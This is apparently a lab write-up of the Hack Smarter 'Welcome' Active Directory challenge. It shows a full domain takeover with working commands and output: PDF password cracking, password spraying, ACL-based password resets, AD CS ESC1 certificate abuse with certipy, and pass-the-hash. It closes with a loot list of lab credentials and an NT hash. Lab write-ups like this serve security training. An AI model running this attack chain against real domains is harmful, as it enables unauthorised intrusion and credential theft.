---
title: "HSM - AD WELCOME"
date: 2026-12-24
categories: [CTF, Active Directory]
tags: [active-directory, password-spraying, acl-abuse, forcechangepassword, genericall, adcs, esc1]
description: Full domain compromise of the Welcome Active Directory lab, chaining a leaked default password found in an HR PDF through a GenericAll and ForceChangePassword ACL abuse chain into an AD CS ESC1 exploit as Domain Admin.
---

**Lab:** Hack Smarter Labs — *Welcome* (Challenge Lab)

**Scenario:** You are a member of the Hack Smarter Red Team. During a phishing engagement, you retrieved credentials for the client's Active Directory environment. Use these credentials to enumerate the environment, elevate your privileges, and demonstrate impact for the client.

## Techniques Used

`SMB share enumeration` · `Credential discovery in a protected PDF` · `Password spraying` · `ACL abuse (GenericAll)` · `ACL abuse (ForceChangePassword)` · `AD CS ESC1` · `Pass-the-Hash`

> **Attack path (TL;DR):** Starting creds for **e.hills** → read the **Human Resources** share → crack a password-protected PDF → find a default password inside it → password spray that default password → land on **a.harris** → `GenericAll` over **i.park** → reset i.park's password → i.park's `ForceChangePassword` over **svc_ca** and **svc_web** → reset both → **svc_ca** has enrollment rights on a vulnerable certificate template → **ESC1** → request a cert as Administrator → recover the NT hash → Domain Admin.

---

## Starting Credentials

```
e.hills : Il0vemyj0b2025!
```

Target: `10.1.80.208`

---

## Recon

```bash
nmap --privileged -sC -sV -Pn -vv --min-rate 10000 -p- 10.1.80.208
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49679/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
```

The SSL certificate and RDP NTLM info confirm the target as the Domain Controller:

```
DNS_Domain_Name: WELCOME.local
NetBIOS_Computer_Name: DC01
DNS_Computer_Name: DC01.WELCOME.local
```

SMB signing is enabled and required, so relay attacks are off the table here — straightforward credential abuse is the way in.

---

## Enumeration as e.hills

### SMB Shares

```bash
nxc smb 10.1.80.208 -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

```
Share           Permissions     Type       Remark
-----           -----------     ----       ------
ADMIN$                          DISKTREE   Remote Admin
C$                              DISKTREE   Default share
Human Resources READ            DISKTREE   
IPC$            READ            IPC        Remote IPC
NETLOGON        READ            DISKTREE   Logon server share 
SYSVOL          READ            DISKTREE   Logon server share 
```

The **Human Resources** share is readable with this account — that's the foothold worth checking first.

### Accessing the Human Resources Share

```bash
smbclient -U e.hills "//10.1.80.208/Human Resources"
smb: \> dir
```

```
Welcome 2025 Holiday Schedule.pdf
Welcome Benefits.pdf
Welcome Handbook Excerpts.pdf
Welcome Performance Review Guide.pdf
Welcome Start Guide.pdf
```

Four of the five PDFs are unremarkable. The fifth, **`Welcome Start Guide.pdf`**, is password protected — which on its own is a signal that it's worth cracking.

### Cracking the Protected PDF

```bash
perl /usr/share/john/pdf2john.pl 'Welcome Start Guide.pdf' > pdf_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt pdf_hash.txt
```

The PDF's password cracks to: **`humanresources`**

### Viewing the PDF

Opening the file reveals an HR onboarding guide — and it contains exactly what you'd hope to find in an onboarding document: a default account password.

![HR onboarding guide showing a temporary/default password of Welcome2025!@](/assets/welcome/03-pdf-default-password.png)

```
Temporary/default password: Welcome2025!@
```

This is a classic case of a document meant to help new employees also handing attackers a working credential — HR onboarding guides, IT runbooks, and internal wikis are exactly the kind of share content worth digging through.

---

## Password Spraying

With a plausible default password in hand, spray it across the known user list:

```bash
nxc smb 10.1.80.208 -u users.txt -p 'Welcome2025!@' --continue-on-success
```

```
[-] WELCOME.local\e.hills:Welcome2025!@ STATUS_LOGON_FAILURE 
[-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LOGON_FAILURE 
[-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGON_FAILURE 
[-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_FAILURE 
[-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOGON_FAILURE 
[+] WELCOME.local\a.harris:Welcome2025!@ 
[-] WELCOME.local\svc_ca:Welcome2025!@ STATUS_LOGON_FAILURE 
[-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON_FAILURE 
```

One hit: **a.harris** never changed their default password.

### Domain User Enumeration

While we're here, dump the full user list for context:

```bash
nxc smb 10.1.80.208 -u 'e.hills' -p 'Il0vemyj0b2025!' --users
```

```
Administrator   Built-in account for administering the computer/domain 
Guest           Built-in account for guest access to the computer/domain 
krbtgt          Key Distribution Center Service Account 
e.hills
j.crickets
e.blanch
i.park          IT Intern 
j.johnson
a.harris
svc_ca
svc_web         Web Server in Progress 
```

Worth noting: **i.park** is described as an "IT Intern" — often a sign of elevated-but-not-fully-trusted access, which lines up with what we find later.

### Dead Ends (for completeness)

A few avenues were checked and ruled out for e.hills:

```bash
impacket-GetUserSPNs 'WELCOME.local/e.hills:Il0vemyj0b2025!' -dc-ip 10.1.80.208 -request -outputfile hashes.txt
# No accounts associated with SPNs
```

```bash
certipy-ad find -u 'e.hills@WELCOME.local' -p 'Il0vemyj0b2025!' -dc-ip 10.1.80.208 -vulnerable -stdout
# Could not find any certificate templates
```

RDP is open on the DC with e.hills' creds, but it doesn't lead anywhere further without more privileges:

```bash
xfreerdp /v:10.1.80.208 /u:e.hills /p:'Il0vemyj0b2025!' /cert:ignore +clipboard /dynamic-resolution
```

### BloodHound as e.hills

```bash
nxc ldap 10.1.80.208 -u 'e.hills' -p 'Il0vemyj0b2025!' --bloodhound --collection All --dns-server 10.1.80.208
```

![BloodHound showing e.hills' group memberships — standard Domain Users and built-in groups, nothing privileged](/assets/welcome/01-bloodhound-ehills-memberof.png)

![BloodHound showing e.hills has Enroll rights on standard certificate templates via Domain Users](/assets/welcome/02-bloodhound-ehills-outbound.png)

e.hills sits in nothing but default groups (Domain Users, Authenticated Users, etc.) and only has the standard `Enroll` rights every domain user gets on basic certificate templates (EFS, ClientAuth, UserSignature, User). Nothing privileged here — time to pivot to the account found through spraying.

---

## Enumeration as a.harris

```bash
nxc smb 10.1.80.208 -u 'a.harris' -p 'Welcome2025!@'
```

```
[+] WELCOME.local\a.harris:Welcome2025!@ 
```

Shares for this account turn up nothing new beyond what e.hills already had access to.

### BloodHound as a.harris

![BloodHound showing a.harris is a member of HR and a few standard groups](/assets/welcome/04-bloodhound-aharris-memberof.png)

![BloodHound showing a.harris has GenericAll over i.park via membership in HR](/assets/welcome/05-bloodhound-aharris-genericall-ipark.png)

a.harris is a member of the **HR** group, and HR holds a **`GenericAll`** permission over **i.park**. `GenericAll` is about as good as it gets — full control over the target object, including the ability to reset its password outright.

### Resetting i.park's Password

```bash
nxc smb 10.1.80.208 --dns-server 10.1.80.208 \
    -u 'a.harris' \
    -p 'Welcome2025!@' \
    -M change-password \
    -o USER='i.park' NEWPASS='Password123!'
```

```
[+] Successfully changed password for i.park
```

---

## Enumeration as i.park

```bash
nxc smb 10.1.80.208 -u 'i.park' -p 'Password123!'
```

```
[+] WELCOME.local\i.park:Password123! 
```

Recall from the earlier user enumeration: i.park is described as an **IT Intern**.

### BloodHound as i.park

![BloodHound showing i.park is a member of HelpDesk and IT, alongside standard groups](/assets/welcome/06-bloodhound-ipark-memberof.png)

![BloodHound showing the HelpDesk group has ForceChangePassword over svc_ca and svc_web](/assets/welcome/07-bloodhound-ipark-forcechangepassword.png)

i.park is a member of **IT** and **HelpDesk**, and the **HelpDesk** OU/group carries **`ForceChangePassword`** rights over both **svc_ca** and **svc_web**. Unlike `GenericAll`, `ForceChangePassword` only lets you reset the target's password — but that's all we need here.

### Resetting Both Service Account Passwords

```bash
nxc smb 10.1.80.208 --dns-server 10.1.80.208 \
    -u 'i.park' \
    -p 'Password123!' \
    -M change-password \
    -o USER='svc_ca' NEWPASS='Password123!'
```

```
[+] Successfully changed password for svc_ca
```

```bash
nxc smb 10.1.80.208 --dns-server 10.1.80.208 \
    -u 'i.park' \
    -p 'Password123!' \
    -M change-password \
    -o USER='svc_web' NEWPASS='Password123!'
```

```
[+] Successfully changed password for svc_web
```

---

## Enumeration as svc_web

```bash
nxc smb 10.1.80.208 -u 'svc_web' -p 'Password123!'
```

```
[+] WELCOME.local\svc_web:Password123! 
```

### BloodHound for svc_web

![BloodHound showing svc_web's group memberships — nothing beyond standard groups](/assets/welcome/08-bloodhound-svcweb-memberof.png)

![BloodHound showing svc_web only has standard Enroll rights via Domain Users, nothing privileged](/assets/welcome/09-bloodhound-svcweb-outbound.png)

From the BloodHound visualization, svc_web isn't that interesting — it has no special object control beyond the default certificate enrollment rights every domain user gets. This account turned out to be a dead end; the real path runs through svc_ca instead.

---

## Enumeration as svc_ca

```bash
nxc rdp 10.1.80.208 -u 'svc_ca' -p 'Password123!'
```

```
[+] WELCOME.local\svc_ca:Password123!
```

### BloodHound for svc_ca

![BloodHound showing svc_ca's group memberships](/assets/welcome/10-bloodhound-svcca-memberof.png)

![BloodHound showing svc_ca has enrollment rights on WELCOME-TEMPLATE, a custom certificate template](/assets/welcome/11-bloodhound-svcca-outbound-esc1.png)

This is where it gets interesting. From the BloodHound visualization, **svc_ca** has outbound permissions on the **WELCOME-TEMPLATE** object — specifically, `SVC_CA@WELCOME.LOCAL` has **enrollment rights** against `WELCOME-TEMPLATE@WELCOME.LOCAL`, a custom (non-default) Certificate Template. A custom template with enrollment rights for a low-privileged account is always worth checking with Certipy.

---

## AD CS Enumeration — ESC1

```bash
certipy-ad find -u 'svc_ca@WELCOME.local' -p 'Password123!' \
  -dc-ip 10.1.80.208 -vulnerable -stdout
```

```
[!] Vulnerabilities
      ESC1 : Enrollee supplies subject and template allows client authentication.
```

### What is ESC1?

ESC1 is an Active Directory Certificate Services (AD CS) vulnerability that occurs when a certificate template allows a low-privileged user to request an authentication certificate while specifying another user's identity. This lets an attacker request a certificate **as a Domain Admin**, entirely through the certificate enrollment process.

### Exploiting ESC1 — Request a Certificate Impersonating a Domain Administrator

```bash
certipy-ad req -u 'svc_ca@WELCOME.local' -p 'Password123!' \
  -ca 'WELCOME-CA' \
  -template 'Welcome-Template' \
  -upn 'administrator@WELCOME.local' \
  -dc-ip 10.1.80.208 \
  -target 10.1.80.208
```

```
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@WELCOME.local'
[*] Saving certificate and private key to 'administrator.pfx'
```

### Authenticating with the Certificate to Obtain a TGT and NT Hash

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.80.208
```

```
[*] SAN UPN: 'administrator@WELCOME.local'
[*] Using principal: 'administrator@welcome.local'
[*] Got TGT
[*] Wrote credential cache to 'administrator.ccache'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

### Domain Admin — Pass-the-Hash

```bash
nxc smb 10.1.80.208 -u 'administrator' -H '0cf1b799460a39c852068b7c0574677a'
```

```
[+] WELCOME.local\administrator:0cf1b799460a39c852068b7c0574677a (Pwn3d!)
```

**Domain compromised.** 🏁

---

## Appendix — Loot

### Credentials Discovered

```
e.hills   : Il0vemyj0b2025!                                 (starting creds)
a.harris  : Welcome2025!@                                    (password spray — default password from HR PDF)
i.park    : Password123!                                     (reset via a.harris' GenericAll)
svc_ca    : Password123!                                     (reset via i.park's ForceChangePassword)
svc_web   : Password123!                                     (reset via i.park's ForceChangePassword)
Administrator : NT 0cf1b799460a39c852068b7c0574677a          (ESC1 → PKINIT)
```

### Techniques Used

`SMB share enumeration` · `Credential discovery in a protected PDF` · `Password spraying` · `GenericAll abuse` · `ForceChangePassword abuse` · `AD CS ESC1` · `Pass-the-Hash`
